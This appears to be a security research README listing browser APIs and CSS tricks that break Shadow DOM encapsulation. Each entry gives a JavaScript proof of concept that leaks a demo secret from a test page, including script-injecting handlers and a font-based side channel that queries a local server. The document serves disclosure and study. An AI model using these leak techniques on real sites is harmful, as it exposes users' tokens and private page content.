# Shadow Breakers
This document lists JavaScript APIs to which encapsulation by the Shadow DOM does not apply. It does not include APIs that allow access by explicitly passing a ShadowRoot, such as `getHTML()`. The list includes only cases where at least the text content placed in the Shadow DOM can be leaked.

The purpose of this document is to show that Shadow DOM encapsulation is not perfect, especially that it should not be used as a security boundary. (Shadow DOM is not a security feature.) Please also refer to my slides from Shibuya.XSS techtalk #13: (English:[Shadow DOM & Security - Exploring the boundary between light and shadow](https://speakerdeck.com/masatokinugawa/shadow-dom-and-security-exploring-the-boundary-between-light-and-shadow) / 日本語: [Shadow DOMとセキュリティ - 光と影の境界を探る](https://speakerdeck.com/masatokinugawa/shibuya-dot-xss-techtalk-number-13)).

The following PoCs show that encapsulation is broken by the fact that JavaScript executed outside the Shadow DOM can access the secret text (`deadbeef`) placed inside. You can test the leaks by executing the JavaScript code listed below from the browser's developer console on [this test page](https://masatokinugawa.github.io/shadow_breakers/testpage.html).

If you find an interesting way to leak the text, let me know! :)

## Selection.prototype.anchorNode
```js
window.find('This is a secret:'); // for selecting string placed in Shadow area without user interaction
node = getSelection().anchorNode;
root = node.getRootNode();
if(root instanceof ShadowRoot){
  alert(root.querySelector('#secret').textContent);
}
```
### Impact
DOM node-level access

### Affected browsers
Firefox

### Credits
[Ankur Sundara](https://blog.ankursundara.com/shadow-dom/)

## Selection.prototype.focusNode
```js
window.find('This is a secret:'); // for selecting string placed in Shadow area without user interaction
node = getSelection().focusNode;
root = node.getRootNode();
if(root instanceof ShadowRoot){
  alert(root.querySelector('#secret').textContent);
}
```
### Impact
DOM node-level access

### Affected browsers
Firefox

## Selection.prototype.getRangeAt
```js
window.find('This is a secret:'); // for selecting string placed in Shadow area without user interaction
node = getSelection().getRangeAt(0).commonAncestorContainer;// or startContainer or endContainer
root = node.getRootNode();
if(root instanceof ShadowRoot){
  alert(root.querySelector('#secret').textContent);
}
```
### Impact
DOM node-level access

### Affected browsers
Firefox

## Selection.prototype.toString
```js
// For Chrome / Firefox
window.find('This is a secret:'); // for selecting string placed in Shadow area without user interaction
document.execCommand('selectAll');// Maximize the selection range
alert(getSelection().toString());
```
```js
// For Safari
// Click Shadow area
window.onclick = function(event) {
  if (event.target === shost && window.find("Shadow DOM", false, true) || window.find("contenteditable", false, false)) {
    window.find('This is a secret:', false, true);
    window.find('This is a secret:', false, false);
    document.execCommand('selectAll');
    alert(getSelection().toString());
  }
}
```
### Impact
text access

### Affected browsers
Chrome, Firefox, Safari

### Notes
To reproduce this on Safari, focus must be set to an element inside the Shadow DOM before executing `window.find()`.

### Credits
[Ankur Sundara](https://blog.ankursundara.com/shadow-dom/)

## window.find
```js
// For Chrome / Firefox
result = [];
prefix = 'This is a secret: ';
chars = 'abcdef';
secretLength = 8;
while (result.length !== secretLength) {
  for (i = 0; i < chars.length; i++) {
    char = chars[i];
    if (window.find(`${prefix}${char}`)) {
      result.push(char);
      prefix += char;
      window.getSelection().removeAllRanges();
    }
  }
}
alert(result.join(''));
```
```js
// For Safari
// Click Shadow area
window.onclick = function(event) {
  if (event.target === shost && window.find("Shadow DOM", false, true) || window.find("contenteditable", false, false)) {
    result = [];
    prefix = 'This is a secret: ';
    chars = 'abcdef';
    secretLength = 8;
    while (result.length !== secretLength) {
      for (i = 0; i < chars.length; i++) {
        char = chars[i];
        if (window.find(`${prefix}${char}`, false, false) || window.find(`${prefix}${char}`, false, true)) {
          result.push(char);
          prefix += char;
          window.find("Shadow DOM", false, true);
        }
      }
    }
    alert(result.join(''));
  }
}
```
### Impact
text access

### Affected browsers
Chrome, Firefox, Safari

### Notes
* To reproduce this on Safari, focus must be set to an element inside the Shadow DOM before executing `window.find()`.

### Credits
[Ankur Sundara](https://blog.ankursundara.com/shadow-dom/)

## document.execCommand('insertHTML')
```js
window.find('contenteditable area'); // for selecting string placed in Shadow area without user interaction
document.execCommand('insertHTML',false,'<iframe onload=alert(getRootNode().querySelector("#secret").textContent)>');
```
### Impact
DOM node-level access

### Affected browsers
Chrome, Firefox, Safari

### Notes
* To reproduce this on Safari, focus must be set to an element inside the Shadow DOM before executing `window.find()`.
* Additionally, Safari adds HTML inside the shadow but performs HTML sanitization, so the DOM node-level access is only possible if the bypass succeeds. The above PoC can not bypass the sanitization.

### Credits
[Ankur Sundara](https://blog.ankursundara.com/shadow-dom/)

## Event.prototype.originalTarget
```js
//Put mouse cursor on Shadow area
window.onmousemove = function(event){
  elem = event.originalTarget;
  root = elem.getRootNode();
  if(root instanceof ShadowRoot){
    alert(root.querySelector('#secret').textContent);
  }
}
```
### Impact
DOM node-level access

### Affected browsers
Firefox

## Event.prototype.explicitOriginalTarget
```js
// Put mouse cursor on Shadow area
window.onmousemove = function(event){
  elem = event.explicitOriginalTarget;
  root = elem.getRootNode();
  if(root instanceof ShadowRoot){
    alert(root.querySelector('#secret').textContent);
  }
}
```
### Impact
DOM node-level access

### Affected browsers
Firefox

## UIEvent.prototype.rangeParent
```js
// Put mouse cursor on Shadow area
window.onmousemove = function(event){
  elem = event.rangeParent;
  root = elem.getRootNode();
  if(root instanceof ShadowRoot){
    alert(root.querySelector('#secret').textContent);
  }
}
```
### Impact
DOM node-level access

### Affected browsers
Firefox

## DataTransfer.prototype.mozSourceNode
```js
// Drag something placed in Shadow area
window.ondrag = function(event){
  node = event.dataTransfer.mozSourceNode;
  root = node.getRootNode();
  if(root instanceof ShadowRoot){
    alert(root.querySelector('#secret').textContent);
  }
}
```
### Impact
DOM node-level access

### Affected browsers
Firefox

## DataTransfer.prototype.getData
```js
// for Chrome / Firefox
// Drag selected Shadow area. Leaks also occur in Safari if you manually select and drag the secret text
window.find('This is a secret:');
document.execCommand('selectAll');
window.ondragstart = function(event){
  alert(event.dataTransfer.getData('text'));
}
```
### Impact
text access, attribute value access

### Affected browsers
Chrome, Firefox, Safari

### Notes
* `getData('text/html')` can leak not only text but also attribute values.

## InputEvent.prototype.getTargetRanges
```js
// Type something into the contenteditable area inside Shadow area
window.onbeforeinput = (event) => {
  targetRanges = event.getTargetRanges();
  node = targetRanges[0].endContainer;// or startContainer
  root = node.getRootNode();
  if(root instanceof ShadowRoot){
    alert(root.querySelector('#secret').textContent);
  }  
}
```
### Impact
DOM node-level access

### Affected browsers
Chrome < 156, Firefox, Safari

## Window.prototype.frameElement
```js
// Requires a Shadow DOM that has a named iframe
host = document.body.appendChild(document.createElement('div'));
host.attachShadow({mode: 'closed'}).innerHTML = '<p id="secret">deadbeef</p><iframe name="inner"></iframe>';

root = window.open('', 'inner').frameElement.getRootNode();
alert(root.querySelector('#secret').textContent);
```
### Impact
DOM node-level access

### Affected browsers
Chrome

### Notes
* The iframe needs a `name` when it is inserted. If it has no `name` but sends a message to the page, `event.source` can be used instead of `window.open()`.
* If the iframe is cross-origin, navigate it to `about:blank` first (`window.open('about:blank', 'inner')`). This does not work on an iframe with `sandbox` and without `allow-same-origin`.
* Also discussed in [WICG/webcomponents#507](https://github.com/WICG/webcomponents/issues/507).

## CustomElementRegistry.prototype.define
```js
// Requires a Shadow DOM that has an undefined element
host = document.body.appendChild(document.createElement('div'));
host.attachShadow({mode: 'closed'}).innerHTML = '<p id="secret">deadbeef</p><not-defined></not-defined>';

customElements.define('not-defined', class extends HTMLElement {
  connectedCallback() {
    alert(this.getRootNode().querySelector('#secret').textContent);
  }
});
```
### Impact
DOM node-level access

### Affected browsers
Chrome

### Notes
* A Shadow DOM with its own `customElementRegistry` is not affected.

## Event.prototype.target
```js
// Click the secret text inside Shadow area
window.addEventListener('click', event => { clickEvent = event; }, true);
window.addEventListener('DOMActivate', () => {
  root = clickEvent.target.getRootNode();
  if(root instanceof ShadowRoot){
    alert(root.querySelector('#secret').textContent);
  }
}, true);
```
### Impact
DOM node-level access

### Affected browsers
Chrome < 160

### Notes
* `DOMActivate` is dispatched after the `click` event, while `clickEvent.target` still holds the original target.
* Any clickable element in the Shadow DOM works, unless the click is canceled with `preventDefault()`.

## MouseEvent.prototype.relatedTarget
```js
// Move the mouse cursor onto the secret text and then out of Shadow area
host = shost;
host.style.padding = host.style.border = '0'; // the cursor must leave directly from an inner element
window.addEventListener('pointerout', event => {
  if (event.target !== host) return;
  iframe = document.body.appendChild(document.createElement('iframe'));
  iframe.contentDocument.body.appendChild(host);
}, true);
window.addEventListener('pointerover', event => {
  root = event.relatedTarget?.getRootNode();
  if(root instanceof ShadowRoot){
    alert(root.querySelector('#secret').textContent);
  }
}, true);
```
### Impact
DOM node-level access

### Affected browsers
Chrome < 160

### Notes
* `relatedTarget` is not retargeted because the host is moved to another document between the two events.

## Range.prototype.expand
```js
shost.style.display = 'inline';
shost.before('x');
range = document.createRange();
range.setStart(shost.previousSibling, 0);
range.collapse(true);
range.expand('sentence');
root = range.startContainer.getRootNode();
if(root instanceof ShadowRoot){
  alert(root.querySelector('#secret').textContent);
}
```
### Impact
DOM node-level access

### Affected browsers
Chrome < 157

## CanvasPaintEvent.prototype.changedElements
```js
// Requires a Shadow DOM that has an element with the `drawable` attribute
host = document.body.appendChild(document.createElement('div'));
host.attachShadow({mode: 'closed'}).innerHTML = '<p id="secret">deadbeef</p><b drawable>x</b>';

canvas = document.body.appendChild(document.createElement('canvas'));
canvas.setAttribute('content', 'drawable');
canvas.appendChild(host);
canvas.onpaint = event => {
  root = event.changedElements[0].getRootNode();
  alert(root.querySelector('#secret').textContent);
};
```
### Impact
DOM node-level access

### Affected browsers
Chrome >= 157

## CanvasRenderingContext2D.prototype.drawElementImage
```js
canvas = document.body.appendChild(document.createElement('canvas'));
canvas.width = 600;
canvas.setAttribute('content', 'drawable');
shost.setAttribute('drawable', '');
canvas.appendChild(shost);
canvas.onpaint = () => {
  canvas.onpaint = null;
  canvas.getContext('2d').drawElementImage(shost, 0, 0);
  console.log(canvas.toDataURL()); // image of the Shadow DOM
};
```
### Impact
pixel access

### Affected browsers
Chrome >= 157

### Notes
* The text can be recovered from the pixels, for example by setting a known font on the host and comparing glyphs.

## PerformanceNavigationTiming.prototype.notRestoredReasons
```js
// 1. On the test page: create a Shadow DOM that has an iframe
host = document.body.appendChild(document.createElement('div'));
host.attachShadow({mode: 'closed'}).innerHTML = '<iframe src="https://example.com/?secret=deadbeef"></iframe>';
new BroadcastChannel('evict').onmessage = () => {};

// 2. On another page of the same origin, in the same tab: evict the test page from the BFCache and go back
new BroadcastChannel('evict').postMessage(1);
setTimeout(() => history.back(), 500);

// 3. On the test page again
alert(performance.getEntriesByType('navigation')[0].notRestoredReasons.children[0].src);
// This leaks the `src` of the iframe in the shadow DOM
```
### Impact
iframe `src`, `id` and `name` access

### Affected browsers
Chrome

### Notes
* The text content is not leaked, but the `src` can contain a secret such as a token.

## Drag and drop HTML to contenteditable area
```js
img=document.createElement('img');
img.src='#';
img.style="font-size:50px";
img.alt="Drag & drop me to contenteditable area!";
img.setAttribute('onerror','root=getRootNode();if(root instanceof ShadowRoot){alert(root.querySelector("#secret").textContent);}');
document.body.appendChild(img);
```

### Impact
DOM node-level access

### Affected browsers
Firefox

### Notes
* While this isn't a JavaScript API issue, it's worth mentioning.
* Chrome and Safari sanitize the dragged HTML when dropped.

## CSS inheritance

```js
// PoC demonstrating that SecurityMB's font-based leak technique can be applied to Shadow DOM
// https://research.securitum.com/stealing-data-in-great-style-how-to-use-css-to-attack-web-application/
// Before trying:
// 1. Visit my repository: https://github.com/masatokinugawa/PoCs/tree/main/LavaDome/font-ligatures
// 2. Download them locally
// 3. Execute `npm install` and `node index.js`
// Note: This PoC is tested on Chrome and Firefox
const secretChars = "abcdef";
const prefix = "This is a secret: ";
let index = 0;
let foundChars = "";
const style = document.createElement('style');
document.body.appendChild(style);
style.innerHTML = "#shost {font-family:hack;font-size:300px;}";
const defaultWidth = document.body.scrollWidth;
const loadFont = target => {
  const font = new FontFace("hack", `url(http://localhost:3000/?target=${encodeURIComponent(target)})`);
  font.load().then(() => {
    document.fonts.add(font);
    if (defaultWidth < document.body.scrollWidth) {
      foundChars += secretChars[index];
      console.log(`Found: ${foundChars}`);
      index = 0;
    } else {
      index++;
    }
    if (foundChars.length === 8) {
      alert(foundChars);
    } else {
      loadFont(`${prefix}${foundChars}${secretChars[index]}`);
    }
  });
};
loadFont(`${prefix}${secretChars[index]}`);
```
### Impact
text access

### Affected browsers
Chrome, Firefox, Safari

### Notes
* While this isn't a JavaScript API issue, it's worth mentioning.
* [Inherited properties](https://developer.mozilla.org/en-US/docs/Web/CSS/CSS_cascade/Inheritance#inherited_properties) from the Light DOM are applied to the Shadow DOM. This means that CSS-based attacks, such as those [exploiting ligature fonts](https://research.securitum.com/stealing-data-in-great-style-how-to-use-css-to-attack-web-application/), is still possible.
* Unlike other leaks, this behavior (inheritance) is spec'd.
